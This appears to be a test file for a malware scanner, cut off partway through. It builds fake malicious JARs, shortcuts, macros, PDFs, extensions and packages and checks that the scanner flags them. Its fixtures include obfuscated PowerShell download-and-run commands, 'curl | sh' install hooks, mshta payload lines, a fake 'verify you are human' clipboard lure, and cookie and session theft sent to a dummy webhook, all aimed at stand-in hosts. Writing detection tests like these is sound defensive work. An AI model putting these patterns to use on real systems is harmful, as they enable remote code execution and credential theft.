import assert from "node:assert/strict";
import { test } from "node:test";
import { deflateRawSync, deflateSync, gzipSync } from "node:zlib";
import { analyze, detectType } from "../core/analyze.js";
import { crackStrings } from "../core/decoders.js";
import { inflatePartial, unpackAny } from "../core/formats/inflate.js";
import { decompressMacro } from "../core/formats/ole.js";
import { parseClass } from "../core/formats/java.js";

const HOOK = `https://discord.com/api/${"web" + "hooks"}/000000000000000000/this-is-a-harmless-example`;
const PAYLOAD = "https://example.invalid/payload";
const SHELL = "power" + "shell";
const RUN = "Invoke-" + "Expression";
const FETCH = "Download" + "String";
const bytes = (text) => new TextEncoder().encode(text);
const latin = (text) => Uint8Array.from(text, (c) => c.charCodeAt(0));
const wide = (text) => new Uint8Array(Buffer.from(text, "utf16le"));
const join = (...parts) => new Uint8Array(Buffer.concat(parts.map((p) => Buffer.from(typeof p === "string" ? bytes(p) : p))));
const u16 = (n) => [n & 255, (n >> 8) & 255];
const u32 = (n) => [...u16(n & 0xffff), ...u16(n >>> 16)];
const b16 = (n) => [(n >> 8) & 255, n & 255];
const b32 = (n) => [...b16(n >>> 16), ...b16(n & 0xffff)];
const check = (name, content) => analyze(name, typeof content === "string" ? bytes(content) : content);
const ids = (report) => report.findings.map((f) => f.id);
const has = (report, ...wanted) => { for (const id of wanted) assert.ok(ids(report).includes(id), `${id} is missing from ${ids(report)}`); };

function zip(files, flags = 0) {
  const locals = [], central = [];
  let offset = 0;
  for (const [name, content] of files) {
    const raw = Buffer.from(content), packed = deflateRawSync(raw), label = Buffer.from(name);
    locals.push(Buffer.from([...u32(0x04034b50), ...new Array(22).fill(0), ...u16(label.length), 0, 0]), label, packed);
    central.push(Buffer.from([...u32(0x02014b50), 0, 0, 0, 0, ...u16(flags), ...u16(8), ...new Array(8).fill(0), ...u32(packed.length), ...u32(raw.length), ...u16(label.length), ...new Array(12).fill(0), ...u32(offset)]), label);
    offset += 30 + label.length + packed.length;
  }
  return new Uint8Array(Buffer.concat([...locals, ...central, Buffer.from([...u32(0x06054b50), 0, 0, 0, 0, 0, 0, ...u16(files.length), 0, 0, 0, 0, ...u32(offset), 0, 0])]));
}

function javaClass(name, { strings = [], calls = [], hiddenBytes = [], admin = false } = {}) {
  const pool = [];
  const add = (...data) => pool.push(data);
  const utf = (text) => { const raw = [...bytes(text)]; add(1, ...b16(raw.length), ...raw); return pool.length; };
  const type = (text) => { const at = utf(text); add(7, ...b16(at)); return pool.length; };
  const self = type(name), parent = type("java/lang/Object");
  for (const text of strings) { const at = utf(text); add(8, ...b16(at)); }
  const method = (call) => {
    const [owner, label] = call.split(".");
    const ownerAt = type(owner), labelAt = utf(label), kindAt = utf("()V");
    add(12, ...b16(labelAt), ...b16(kindAt));
    add(10, ...b16(ownerAt), ...b16(pool.length));
    return pool.length;
  };
  calls.forEach(method);
  const code = [];
  const push = (n) => (n >= 0 && n < 6 ? [n + 3] : n < 128 ? [0x10, n] : [0x11, ...b16(n)]);
  for (const text of hiddenBytes) {
    code.push(...push(text.length), 0xbc, 8);
    [...text].forEach((c, i) => code.push(0x59, ...push(i), ...push(c.charCodeAt(0)), 0x54));
    code.push(0x57);
  }
  if (admin) code.push(4, 0xb6, ...b16(method("org/bukkit/entity/Player.setOp")));
  code.push(0xb1);
  const codeName = utf("Code"), methodName = utf("run"), methodKind = utf("()V");
  const attribute = [...b16(codeName), ...b32(code.length + 12), 0, 9, 0, 9, ...b32(code.length), ...code, 0, 0, 0, 0];
  return Uint8Array.from([0xca, 0xfe, 0xba, 0xbe, 0, 0, 0, 52, ...b16(pool.length + 1), ...pool.flat(), 0, 1, ...b16(self), ...b16(parent), 0, 0, 0, 0, 0, 1, 0, 9, ...b16(methodName), ...b16(methodKind), 0, 1, ...attribute, 0, 0]);
}

function shortcut({ target, args = "", icon = "", appended = [] }) {
  const local = [...latin(target), 0];
  const info = [...u32(28 + 16 + local.length + 1), ...u32(28), ...u32(1), ...u32(28), ...u32(44), ...u32(0), ...u32(44 + local.length), ...new Array(16).fill(0), ...local, 0];
  const text = (value) => [...u16(value.length), ...wide(value)];
  return Uint8Array.from([
    0x4c, 0, 0, 0, 1, 0x14, 2, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46, ...u32(2 | (args ? 32 : 0) | (icon ? 64 : 0) | 128), ...new Array(36).fill(0), ...u32(7), ...new Array(12).fill(0),
    ...info, ...(args ? text(args) : []), ...(icon ? text(icon) : []), 0, 0, 0, 0, ...appended,
  ]);
}

function tar(files) {
  const parts = files.flatMap(([name, content]) => {
    const raw = Buffer.from(content), header = Buffer.alloc(512);
    header.write(name); header.write(raw.length.toString(8).padStart(11, "0"), 124); header.write("0", 156); header.write("ustar", 257);
    return [header, raw, Buffer.alloc((512 - (raw.length % 512)) % 512)];
  });
  return new Uint8Array(Buffer.concat([...parts, Buffer.alloc(1024)]));
}

function diskImage(files) {
  const image = Buffer.alloc(2048 * (24 + files.length));
  const record = (name, sector, size, flags) => {
    const out = Buffer.alloc((33 + name.length + 1) & ~1);
    out[0] = out.length; out.writeUInt32LE(sector, 2); out.writeUInt32LE(size, 10); out[25] = flags; out[32] = name.length; out.write(name, 33, "latin1");
    return out;
  };
  image[32768] = 1; image.write("CD001", 32769); record("\0", 20, 2048, 2).copy(image, 32768 + 156);
  image[34816] = 255; image.write("CD001", 34817);
  let at = 20 * 2048;
  files.forEach(([name, content, hidden], i) => {
    const entry = record(`${name};1`, 24 + i, content.length, hidden ? 1 : 0);
    entry.copy(image, at); at += entry.length;
    Buffer.from(content).copy(image, (24 + i) * 2048);
  });
  return new Uint8Array(image);
}

function compoundFile(streams, folder = null) {
  const sectors = [];
  const fat = [];
  const store = (data) => {
    const start = sectors.length;
    const count = Math.max(1, Math.ceil(data.length / 512));
    for (let i = 0; i < count; i++) {
      const sector = Buffer.alloc(512);
      Buffer.from(data.subarray(i * 512, (i + 1) * 512)).copy(sector);
      sectors.push(sector);
      fat.push(i + 1 < count ? start + i + 1 : 0xfffffffe);
    }
    return start;
  };
  const entry = (name, type, child, right, start, size) => {
    const out = Buffer.alloc(128);
    out.write(name, 0, "utf16le"); out.writeUInt16LE((name.length + 1) * 2, 64); out[66] = type;
    out.writeUInt32LE(0xffffffff, 68); out.writeUInt32LE(right, 72); out.writeUInt32LE(child, 76); out.writeUInt32LE(start, 116); out.writeUInt32LE(size, 120);
    return out;
  };
  const first = folder ? 2 : 1;
  const entries = [entry("Root Entry", 5, 1, 0xffffffff, 0xfffffffe, 0)];
  if (folder) entries.push(entry(folder, 1, 2, 0xffffffff, 0, 0));
  streams.forEach(([name, data], i) => {
    const padded = Buffer.concat([Buffer.from(data), Buffer.alloc(Math.max(0, 4096 - data.length))]);
    entries.push(entry(name, 2, 0xffffffff, i + 1 < streams.length ? first + i + 1 : 0xffffffff, store(padded), padded.length));
  });
  const directory = store(Buffer.concat(entries));
  const fatSector = sectors.length;
  fat.push(0xfffffffd);
  const table = Buffer.alloc(512, 0xff);
  fat.forEach((n, i) => table.writeUInt32LE(n >>> 0, i * 4));
  const header = Buffer.alloc(512, 0xff);
  Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]).copy(header);
  header.fill(0, 8, 76); header.writeUInt16LE(3, 26); header.writeUInt16LE(9, 30); header.writeUInt16LE(6, 32);
  header.writeUInt32LE(1, 44); header.writeUInt32LE(directory, 48); header.writeUInt32LE(4096, 56); header.writeUInt32LE(0xfffffffe, 60); header.writeUInt32LE(0xfffffffe, 68); header.writeUInt32LE(fatSector, 76);
  return new Uint8Array(Buffer.concat([header, ...sectors, table]));
}

function macroStream(source) {
  const text = latin(`Attribute VB_Name = "Module1"\r\n${source}`);
  const packed = [];
  for (let i = 0; i < text.length; i += 8) packed.push(0, ...text.subarray(i, i + 8));
  assert.ok(packed.length < 4096);
  return Uint8Array.from([9, 9, 9, 1, ...u16((packed.length - 1) | 0xb000), ...packed]);
}
const macroDocument = (source) => compoundFile([["Module1", macroStream(source)]], "VBA");

function dotNet(strings, names = "") {
  const heap = [0];
  for (const text of strings) { const size = text.length * 2 + 1; heap.push(...(size < 128 ? [size] : [0x80 | (size >> 8), size & 255]), ...wide(text), 0); }
  while (heap.length % 4) heap.push(0);
  const labels = [...bytes(`\0${names}\0`)];
  while (labels.length % 4) labels.push(0);
  const stream = (name, at, size) => { const label = [...bytes(name), 0]; while (label.length % 4) label.push(0); return [...u32(at), ...u32(size), ...label]; };
  const directorySize = 20 + 8 + 4 + 12 + 8 + 12 + 8;
  const metadata = [...u32(0x424a5342), 1, 0, 1, 0, 0, 0, 0, 0, ...u32(4), ...bytes("v4.0"), 0, 0, ...u16(2), ...stream("#US", directorySize, heap.length), ...stream("#Strings", directorySize + heap.length, labels.length)];
  while (metadata.length < directorySize) metadata.push(0);
  metadata.push(...heap, ...labels);
  const body = [...u32(72), 2, 0, 5, 0, ...u32(0x2048), ...u32(metadata.length), ...new Array(56).fill(0), ...metadata];
  const image = Buffer.alloc(0x200 + body.length + 64);
  image.write("MZ"); image.writeUInt32LE(0x80, 60); image.write("PE\0\0", 0x80); image.writeUInt16LE(0x14c, 0x84); image.writeUInt16LE(1, 0x86); image.writeUInt16LE(0xe0, 0x94);
  image.writeUInt16LE(0x10b, 0x98); image.writeUInt32LE(0x2000, 0x98 + 96 + 14 * 8); image.writeUInt32LE(72, 0x98 + 96 + 14 * 8 + 4);
  const section = 0x98 + 0xe0;
  image.write(".text", section); image.writeUInt32LE(body.length, section + 8); image.writeUInt32LE(0x2000, section + 12); image.writeUInt32LE(body.length + 64, section + 16); image.writeUInt32LE(0x200, section + 20); image.writeUInt32LE(0x60000020, section + 36);
  Buffer.from(body).copy(image, 0x200);
  return new Uint8Array(image);
}

const encoded = (text) => Buffer.from(text, "utf16le").toString("base64");
const DOWNLOAD_COMMAND = `${RUN} (New-Object Net.WebClient).${FETCH}('${PAYLOAD}')`;

test("the small inflater agrees with zlib and survives cut data", () => {
  const text = bytes("The same words again and again. ".repeat(500) + "end");
  assert.deepEqual(inflatePartial(deflateRawSync(text)).bytes, text);
  assert.deepEqual(inflatePartial(deflateRawSync(text, { level: 0 })).bytes, text);
  assert.deepEqual(unpackAny(new Uint8Array(gzipSync(text))), text);
  assert.deepEqual(unpackAny(new Uint8Array(deflateSync(text))), text);
  const cut = inflatePartial(deflateRawSync(text).subarray(0, 60));
  assert.equal(cut.complete, false);
  assert.ok(cut.bytes.length > 0);
  assert.ok(inflatePartial(deflateRawSync(new Uint8Array(5_000_000)), 100_000).bytes.length <= 100_000);
});

test("scrambled addresses are found without knowing the key", () => {
  const scramble = (text, key) => [...text].map((c, i) => String.fromCharCode(c.charCodeAt(0) ^ key[i % key.length])).join("");
  assert.deepEqual(crackStrings([btoa(PAYLOAD)]), [PAYLOAD]);
  assert.deepEqual(crackStrings([[...PAYLOAD].reverse().join("")]), [PAYLOAD]);
  const key = [17, 92, 5, 120, 61];
  const found = crackStrings([scramble(PAYLOAD, key), scramble("Local Storage folder", key)]);
  assert.ok(found.includes(PAYLOAD) && found.includes("Local Storage folder"));
  assert.deepEqual(crackStrings(["An ordinary sentence.", "net.minecraft.client", "0123456789abcdef0123456789abcdef"]), []);
});

test("Java: a mod that hides its download address and loads code from it is dangerous", async () => {
  const stage = javaClass("mod/Main", { calls: ["java/net/URLClassLoader.<init>"], hiddenBytes: ["http://example.invalid:8080/dl", "java.net.URLClassLoader"] });
  const jar = zip([["fabric.mod.json", `{"name":"Better Torches"}`], ["mod/Main.class", stage]]);
  const report = await check("better-torches.jar", jar);
  has(report, "remote-class", "hidden-address");
  assert.equal(report.verdict, "danger");
  assert.ok(report.facts.some((f) => f.kind === "Minecraft mod (Fabric): Better Torches"));
  assert.ok(report.decoded.some((d) => d.text.includes("example.invalid:8080")));
});

test("Java: a mod that sends the game session to a webhook is dangerous, also when nested", async () => {
  const thief = javaClass("a/B", { strings: [HOOK], calls: ["net/minecraft/class_320.method_1674"] });
  const inner = zip([["a/B.class", thief]]);
  const report = await check("mods.zip", zip([["mods/cape.jar", zip([["META-INF/jars/inner.jar", inner]])]]));
  assert.equal(report.verdict, "danger");
  has(report, "session-sent");
  assert.equal(report.targets[0].id, "minecraft");
  assert.match(report.targets[0].source, /cape\.jar > META-INF\/jars\/inner\.jar > a\/B\.class/);
});

test("Java: ordinary mods and libraries are not blamed", async () => {
  const loader = javaClass("lib/Loader", { strings: ["https://repo1.maven.org/maven2/"], calls: ["java/net/URLClassLoader.<init>"] });
  assert.equal((await check("library.jar", zip([["lib/Loader.class", loader]]))).verdict, "nothing");
  const skins = zip([["a/Skins.class", javaClass("a/Skins", { strings: ["https://api.example.invalid/skin"], calls: ["net/minecraft/client/User.getAccessToken"] })]]);
  const relay = zip([["b/Relay.class", javaClass("b/Relay", { strings: [HOOK] })]]);
  assert.equal((await check("skins.jar", skins)).verdict, "nothing");
  const pack = await check("modpack.zip", zip([["mods/skins.jar", skins], ["mods/relay.jar", relay]]));
  assert.notEqual(pack.verdict, "danger");
});

test("Java: a protected jar is a limit, not a crime", async () => {
  const report = await check("paid.jar", zip([["a/a.class", javaClass("a/a", { strings: ["ALLATORIxDEMO"] })]]));
  assert.equal(report.verdict, "unreadable");
  assert.equal(report.findings.length, 0);
});

test("Java: a chat backdoor in a server plugin is found", async () => {
  const report = await check("chat.jar", zip([["plugin.yml", "name: Chat\nmain: c.Chat\n"], ["c/Chat.class", javaClass("c/Chat", { calls: ["org/bukkit/event/player/AsyncPlayerChatEvent.getMessage"], admin: true })]]));
  has(report, "chat-admin");
  assert.equal(report.verdict, "suspicious");
  assert.ok(report.facts.some((f) => f.kind === "Minecraft server plugin: Chat"));
});

test("Java: a jar with fake password marks is still read", async () => {
  const report = await check("x.jar", zip([["a/B.class", javaClass("a/B", { strings: [HOOK], calls: ["net/minecraft/util/Session.func_148254_d"] })]], 1));
  has(report, "fake-locks", "session-sent");
  assert.equal(report.verdict, "danger");
});

test("shortcuts: a fake PDF that starts a hidden download is dangerous", async () => {
  const report = await check("invoice.pdf.lnk", shortcut({ target: `C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\${SHELL}.exe`, args: `${" ".repeat(300)}-w hidden -enc ${encoded(DOWNLOAD_COMMAND)}`, icon: "C:\\Program Files\\Reader\\AcroRd32.exe" }));
  has(report, "shortcut-padding", "shortcut-disguise", "shortcut-remote");
  assert.equal(report.verdict, "danger");
  assert.ok(report.decoded.some((d) => d.text.includes(PAYLOAD)));
});

test("shortcuts: normal ones have no findings", async () => {
  for (const link of [{ target: "C:\\Program Files\\Editor\\editor.exe", args: "--new-window" }, { target: "C:\\Windows\\System32\\cmd.exe", args: "/k C:\\Tools\\setup-env.bat" }, { target: "C:\\Files\\notes.txt" }]) {
    assert.equal((await check("notes.txt.lnk", shortcut(link))).findings.filter((f) => f.weight >= 30 && link.target.endsWith("notes.txt")).length, 0);
    assert.equal((await check("Tool.lnk", shortcut(link))).verdict, "nothing");
  }
});

test("internet shortcuts: a remote share is suspicious, a website is not", async () => {
  assert.equal((await check("a.url", "[InternetShortcut]\r\nURL=file://example.invalid@80/share/invoice.vbs\r\n")).verdict, "suspicious");
  assert.equal((await check("a.url", "[InternetShortcut]\r\nURL=https://example.invalid/game\r\nIconIndex=0\r\n")).verdict, "nothing");
});

const extension = (manifest, script, name = "bg.js") => {
  const body = zip([["manifest.json", JSON.stringify({ manifest_version: 3, name: "Helper", ...manifest })], [name, script]]);
  return join([0x43, 0x72, 0x32, 0x34, ...u32(3), ...u32(4), 1, 2, 3, 4], body);
};
test("extensions: cookies sent to a webhook are dangerous, wide permissions alone are not", async () => {
  const wideAccess = { permissions: ["cookies", "storage"], host_permissions: ["<all_urls>"] };
  const bad = await check("helper.crx", extension(wideAccess, `chrome.cookies.getAll({}, (c) => fetch("${HOOK}", { method: "POST", body: JSON.stringify(c) }));`));
  assert.equal(bad.type, "Browser extension");
  assert.equal(bad.verdict, "danger");
  has(bad, "session-sent", "extension-cookies");
  const wrapped = join([0x43, 0x72, 0x32, 0x34, ...u32(3), ...u32(0)], extension(wideAccess, "1;"));
  assert.ok((await check("helper.crx", wrapped)).facts.some((f) => f.kind === "Browser extension: Helper"));
  const good = await check("helper.crx", extension(wideAccess, "chrome.cookies.getAll({ domain: location.host }, console.log);"));
  assert.equal(good.verdict, "nothing");
  assert.ok(good.facts.some((f) => f.abilities?.includes("read login cookies")));
});

test("scripts: PowerShell tricks are undone", async () => {
  const chars = (text) => [...text].map((c) => `[char]${c.charCodeAt(0)}`).join("+");
  const cases = {
    switch: `${SHELL} -nop -EncodedCommand ${encoded(DOWNLOAD_COMMAND)}`,
    gzip: `$d=[Convert]::FromBase64String("${gzipSync(DOWNLOAD_COMMAND).toString("base64")}"); $s=New-Object IO.Compression.GzipStream`,
    variable: `$data = "${deflateRawSync(DOWNLOAD_COMMAND).toString("base64")}"\n$x = New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String($data))`,
    chars: `& (${chars(DOWNLOAD_COMMAND)})`,
    list: `([char[]](${[...DOWNLOAD_COMMAND].map((c) => c.charCodeAt(0)).join(",")})) -join ''`,
    format: `$c.("{2}{0}{1}" -f 'load','String','Down').Invoke("x")`,
    reversed: `$a = "${[...DOWNLOAD_COMMAND.replaceAll("'", "")].reverse().join("")}"[-1..-900] -join ''`,
    ticks: `$c."Down\`load\`String"('ht'+'tps://exa'+'mple.invalid/payload')`,
  };
  for (const [name, source] of Object.entries(cases)) {
    const report = await check("run.ps1", source);
    assert.ok(report.decoded.some((d) => /example\.invalid|DownloadString/.test(d.text)), `${name} was not decoded`);
  }
});

test("scripts: batch and Visual Basic tricks are undone", async () => {
  const batch = `@echo off\r\nset "a=xpowers"\r\nset b=hell.exe\r\n%a:~1,6%%b% -w hidden -c "i^e^x (i^w^r ${PAYLOAD})"\r\n`;
  const first = await check("run.bat", batch);
  assert.ok(first.decoded.some((d) => d.text.includes(`${SHELL}.exe -w hidden`) && d.text.includes("iex (iwr")));
  has(first, "hidden-command");
  const script = `Set s = CreateObject("WScr" & "ipt.Sh" & Chr(101) & "ll")\r\ns.Run StrReverse("${[...`mshta ${PAYLOAD}`].reverse().join("")}")`;
  const second = await check("run.vbs", script);
  assert.ok(second.decoded.some((d) => d.text.includes("WScript.Shell") && d.text.includes(`mshta ${PAYLOAD}`)));
  const third = await check("hello.vbe", "#@~^DgAAAA==\\ko$K6,JC\x7fV^GJqAQAAA==^#~@");
  assert.ok(third.decoded.some((d) => d.text === `MsgBox "Hello"`));
});

test("scripts: ordinary ones are not blamed for joining text", async () => {
  assert.equal((await check("build.ps1", `$name = "Release"\n$path = "C:\\out\\" + $name\nGet-ChildItem $path | ForEach-Object { Write-Host "$($_.Name)" }`)).findings.length, 0);
  assert.equal((await check("build.bat", `@echo off\r\nset OUT=%~dp0out\r\nif not exist "%OUT%" mkdir "%OUT%"\r\necho ^<done^>\r\n`)).findings.length, 0);
});

test("pages: a fake human check that copies a command is dangerous", async () => {
  const command = `mshta ${PAYLOAD}`;
  const page = (copy) => `<html><h1>Verify you are human</h1><ol><li>Press <b>Windows</b> + <b>R</b></li><li>Press <b>CTRL</b> + <b>V</b></li><li>Press Enter</li></ol><script>${copy}</script></html>`;
  const plain = await check("check.html", page(`button.onclick = () => navigator.clipboard.writeText("${command}")`));
  has(plain, "paste-lure", "fake-check");
  assert.equal(plain.verdict, "danger");
  const hidden = await check("check.html", page(`navigator.clipboard.writeText(atob("${btoa(`${SHELL} -w hidden iwr ${PAYLOAD} | iex`)}"))`));
  assert.equal(hidden.verdict, "danger");
  assert.equal((await check("docs.html", `<p>Install it with this command. Verify you are human.</p><script>navigator.clipboard.writeText("curl ${PAYLOAD} | sh")</script>`)).verdict, "nothing");
});

test("Office: the macro decompressor matches the published example", () => {
  const example = "012fb000236161616263646582660070616768696a013808616b6c00306d6e6f7006710270041072737475761077 78797a003c".replaceAll(" ", "");
  assert.equal(Buffer.from(decompressMacro(Uint8Array.from(Buffer.from(example, "hex")))).toString(), "#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa");
});

const EVIL_MACRO = `Sub AutoOpen()\r\nSet h = CreateObject("MSXML2.XML" & "HTTP")\r\nh.Open "GET", "ht" & "tps://example.invalid/payload"\r\nCreateObject("WScr" & "ipt.Shell").Run "x"\r\nEnd Sub\r\n`;
test("Office: a macro that starts by itself and downloads is dangerous", async () => {
  const old = await check("invoice.doc", macroDocument(EVIL_MACRO));
  has(old, "macro-remote", "hidden-command");
  assert.equal(old.verdict, "danger");
  const modern = await check("invoice.docm", zip([["[Content_Types].xml", "<Types/>"], ["word/vbaProject.bin", macroDocument(EVIL_MACRO)]]));
  assert.equal(modern.verdict, "danger");
});

test("Office: a harmless macro is only a fact", async () => {
  const report = await check("table.xls", macroDocument(`Private Sub Workbook_Open()\r\nWorksheets(1).Range("A1").Value = Date\r\nEnd Sub\r\n`));
  assert.equal(report.verdict, "nothing");
  assert.ok(report.facts.some((f) => f.kind === "Document with macros"));
});

test("Office: remote templates and hidden commands are found, company templates are not blamed", async () => {
  const document = (target, body = "<w:document/>") => zip([["[Content_Types].xml", "<Types/>"], ["word/document.xml", body],
    ["word/_rels/settings.xml.rels", `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="${target}" TargetMode="External"/></Relationships>`]]);
  has(await check("a.docx", document("https://example.invalid/t.dotm")), "remote-template");
  assert.equal((await check("a.docx", document("https://company.sharepoint.com/t.dotx"))).verdict, "nothing");
  assert.equal((await check("a.docx", document("file:///C:\\Templates\\Letter.dotx"))).verdict, "nothing");
  has(await check("a.docx", document("Normal.dotm", `<w:instrText>DDE</w:instrText><w:instrText>AUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText>`)), "document-command");
});

const packaged = (name, content) => [...u32(0), 2, 0, ...latin(name), 0, ...latin(`C:\\${name}`), 0, 0, 0, 3, 0, ...u32(1), 0, ...u32(content.length), ...latin(content)];
test("Office: programs inside documents, RTF and OneNote are taken out and checked", async () => {
  const script = `${SHELL} -w hidden -c "iwr ${PAYLOAD} | iex"`;
  const ole = await check("a.doc", compoundFile([["\x01Ole10Native", Uint8Array.from(packaged("open.bat", script))]]));
  has(ole, "embedded-program", "download-run");
  assert.ok(ole.findings.find((f) => f.id === "download-run").sources[0].includes("open.bat"));
  const native = packaged("open.bat", script).slice(4);
  const object = [1, 5, 0, 0, 2, 0, 0, 0, 8, 0, 0, 0, ...latin("Package"), 0, ...new Array(8).fill(0), ...u32(native.length), ...native];
  const rtf = await check("a.rtf", `{\\rtf1{\\object\\objemb{\\*\\objdata ${Buffer.from(object).toString("hex").replace(/(.{60})/g, "$1\r\n")}}}}`);
  has(rtf, "embedded-program", "download-run");
  const guid = [0xe7, 0x16, 0xe3, 0xbd, 0x65, 0x26, 0x11, 0x45, 0xa4, 0xc4, 0x8d, 0x4d, 0x0b, 0x7a, 0x9e, 0xac];
  const notebook = join([0xe4, 0x52, 0x5c, 0x7b, 0x8c, 0xd8, 0xa7, 0x4d, 0xae, 0xb1, 0x53, 0x78, 0xd0, 0x29, 0x96, 0xd3], new Uint8Array(200), guid, u32(script.length + 11), new Uint8Array(16), `@echo off\r\n${script}`, new Uint8Array(40));
  has(await check("a.one", notebook), "embedded-program", "download-run");
  assert.equal((await check("plain.rtf", `{\\rtf1\\ansi Hello\\par}`)).verdict, "nothing");
});

const pdf = (...objects) => join("%PDF-1.7\n", ...objects.flatMap((o, i) => [`${i + 1} 0 obj\n`, o, "\nendobj\n"]), "trailer << /Root 1 0 R >>\n%%EOF");
test("PDF: launch actions, hidden scripts and attachments are found", async () => {
  has(await check("a.pdf", pdf(`<< /Type /Catalog /OpenAction << /S /L#61unch /Win << /F (cmd.exe) /P (/c start ${PAYLOAD}) >> >> >>`)), "pdf-launch");
  const script = new Uint8Array(deflateSync(`this.exportDataObject({ cName: "open.js", nLaunch: 2 });`));
  const attached = new Uint8Array(deflateSync(`var s = new ActiveXObject("WScript.Shell"); s.Run("${SHELL} -w hidden iwr ${PAYLOAD} | iex");`));
  const report = await check("a.pdf", pdf(
    "<< /Type /Catalog /OpenAction << /S /JavaScript /JS 2 0 R >> >>",
    join(`<< /Length ${script.length} /Filter /FlateDecode >>\nstream\n`, script, "\nendstream"),
    "<< /Type /Filespec /F (open.js) /EF << /F 4 0 R >> >>",
    join(`<< /Type /EmbeddedFile /Length ${attached.length} /Filter /FlateDecode >>\nstream\n`, attached, "\nendstream"),
  ));
  has(report, "pdf-opens-file", "embedded-program", "download-run");
  assert.ok(report.decoded.length >= 0 && report.filesChecked === 2);
  assert.equal((await check("b.pdf", pdf("<< /Type /Catalog >>", "<< /S /JavaScript /JS (this.getField\\(\"total\"\\).value = 1;) >>"))).verdict, "nothing");
});

test("packages: npm and pip install steps are read inside tgz files", async () => {
  const pack = (manifest, extra = []) => new Uint8Array(gzipSync(tar([["package/package.json", JSON.stringify(manifest)], ...extra])));
  has(await check("bad-1.0.0.tgz", pack({ scripts: { preinstall: `curl ${PAYLOAD} | sh` } })), "install-hook");
  const scrambled = `var _0x1a2b=['a'];while(!![]){break}(function(){return parseInt(_0x1a2b)})();`;
  has(await check("bad-1.0.1.tgz", pack({ scripts: { postinstall: "node lib/setup.js" } }, [["package/lib/setup.js", scrambled]])), "install-hidden");
  assert.equal((await check("good-1.0.0.tgz", pack({ homepage: "https://example.invalid", scripts: { postinstall: "node install.js", test: "curl https://example.invalid" } }, [["package/install.js", `require("child_process").execFileSync("node", ["-v"])`]]))).verdict, "nothing");
  const setup = `from setuptools import setup\nimport os, urllib.request\nurllib.request.urlretrieve("https://example.invalid/a.exe", "a.exe")\nos.startfile("a.exe")\nsetup(name="x")\n`;
  has(await check("x-1.0.tar.gz", new Uint8Array(gzipSync(tar([["x-1.0/setup.py", setup]])))), "setup-download-run");
});

test("disk images: files are listed and hidden programs are noticed", async () => {
  const link = shortcut({ target: "C:\\Windows\\System32\\cmd.exe", args: "/c start data.exe" });
  const report = await check("document.iso", diskImage([["DOCUMENT.LNK", link], ["DATA.EXE", bytes("MZ nothing here"), true]]));
  assert.equal(report.type, "Disk image");
  has(report, "image-hidden-program");
  assert.equal(report.filesChecked, 3);
  assert.equal((await check("game.iso", diskImage([["SETUP.TXT", bytes("hello")]]))).verdict, "nothing");
});

test(".NET: user strings are read and protectors are only a limit", async () => {
  const stealer = await check("tool.exe", dotNet([HOOK, "\\Login Data", "encrypted_key", "\\discord\\Local Storage\\leveldb"]));
  assert.equal(stealer.verdict, "danger");
  const hidden = await check("tool.exe", dotNet([btoa(HOOK)]));
  assert.ok(hidden.channels.some((c) => c.id === "webhook"));
  const locked = await check("tool.exe", dotNet(["Hello"], "ConfusedByAttribute"));
  assert.equal(locked.verdict, "unreadable");
  assert.equal(locked.findings.length, 0);
});

test("a blocklist that names a malware server is not blamed", async () => {
  const list = Array.from({ length: 200 }, (_, i) => `||site-${i}.example.com/file/${i}^$document`);
  list.splice(100, 0, "||fivems.lt^$document");
  assert.equal((await check("filters.txt", list.join("\n"))).verdict, "nothing");
  assert.equal((await check("rules.json", JSON.stringify({ requestDomains: list.map((l) => l.slice(2).split(/[/^]/)[0]) }))).verdict, "nothing");
  assert.equal((await check("a.js", `${"const a = 1;\n".repeat(50)}fetch("https://fivems.lt/x");`)).verdict, "danger");
});

test("types are detected for the new formats", () => {
  assert.equal(detectType("a.crx", latin("Cr24\x03\0\0\0")), "Browser extension");
  assert.equal(detectType("a.gz", new Uint8Array([0x1f, 0x8b, 8, 0])), "Compressed archive");
  assert.equal(detectType("a.rtf", latin("{\\rtf1")), "RTF document");
  assert.equal(detectType("a.ps1", new Uint8Array([0xff, 0xfe, 0x41, 0])), "Script or text");
  assert.equal(parseClass(new Uint8Array(30)), null);
});

test("damaged files of every format are handled without a crash", async () => {
  const samples = {
    "a.jar": zip([["a.class", javaClass("a", { strings: [HOOK], hiddenBytes: ["abcdefgh"] })]]), "a.class": javaClass("a", { strings: ["x"], hiddenBytes: ["abcdefgh"] }),
    "a.lnk": shortcut({ target: "C:\\Windows\\System32\\cmd.exe", args: "/c x", icon: "a.pdf" }), "a.crx": extension({ permissions: ["cookies"] }, "1"),
    "a.doc": macroDocument(EVIL_MACRO), "a.rtf": bytes("{\\rtf1{\\*\\objdata 0105000002000000080000005061636b61676500}}"), "a.pdf": pdf("<< /JS (a\\(b) /S /Launch /F <636d64> >>"),
    "a.tgz": new Uint8Array(gzipSync(tar([["a", "b"]]))), "a.tar": tar([["a", "b"]]), "a.iso": diskImage([["A.TXT", bytes("x")]]), "a.exe": dotNet(["Hello world"], "x"),
  };
  let seed = 7;
  const random = (limit) => (seed = (seed * 1103515245 + 12345) & 0x7fffffff) % limit;
  for (const [name, sample] of Object.entries(samples)) {
    for (let round = 0; round < 60; round++) {
      const copy = sample.slice(0, round % 3 ? sample.length : random(sample.length));
      for (let n = 0; n < 1 + (round % 12) && copy.length; n++) copy[random(copy.length)] = [0, 255, 127, random(256)][n % 4];
      const report = await check(name, copy);
      assert.ok(["danger", "suspicious", "unreadable", "nothing"].includes(report.verdict));
      assert.ok(!report.limits.some((l) => l.includes("unusual way")), `${name} round ${round}`);
    }
  }
});

test("bombs and loops stop in time", async () => {
  const started = performance.now();
  const loop = compoundFile([["Data", new Uint8Array(5000)]]);
  const view = new DataView(loop.buffer);
  const table = 512 * (view.getUint32(76, true) + 1);
  for (let i = 0; i < 12; i++) view.setUint32(table + i * 4, i % 3, true);
  await check("loop.doc", loop);
  const bomb = new Uint8Array(gzipSync(new Uint8Array(30_000_000)));
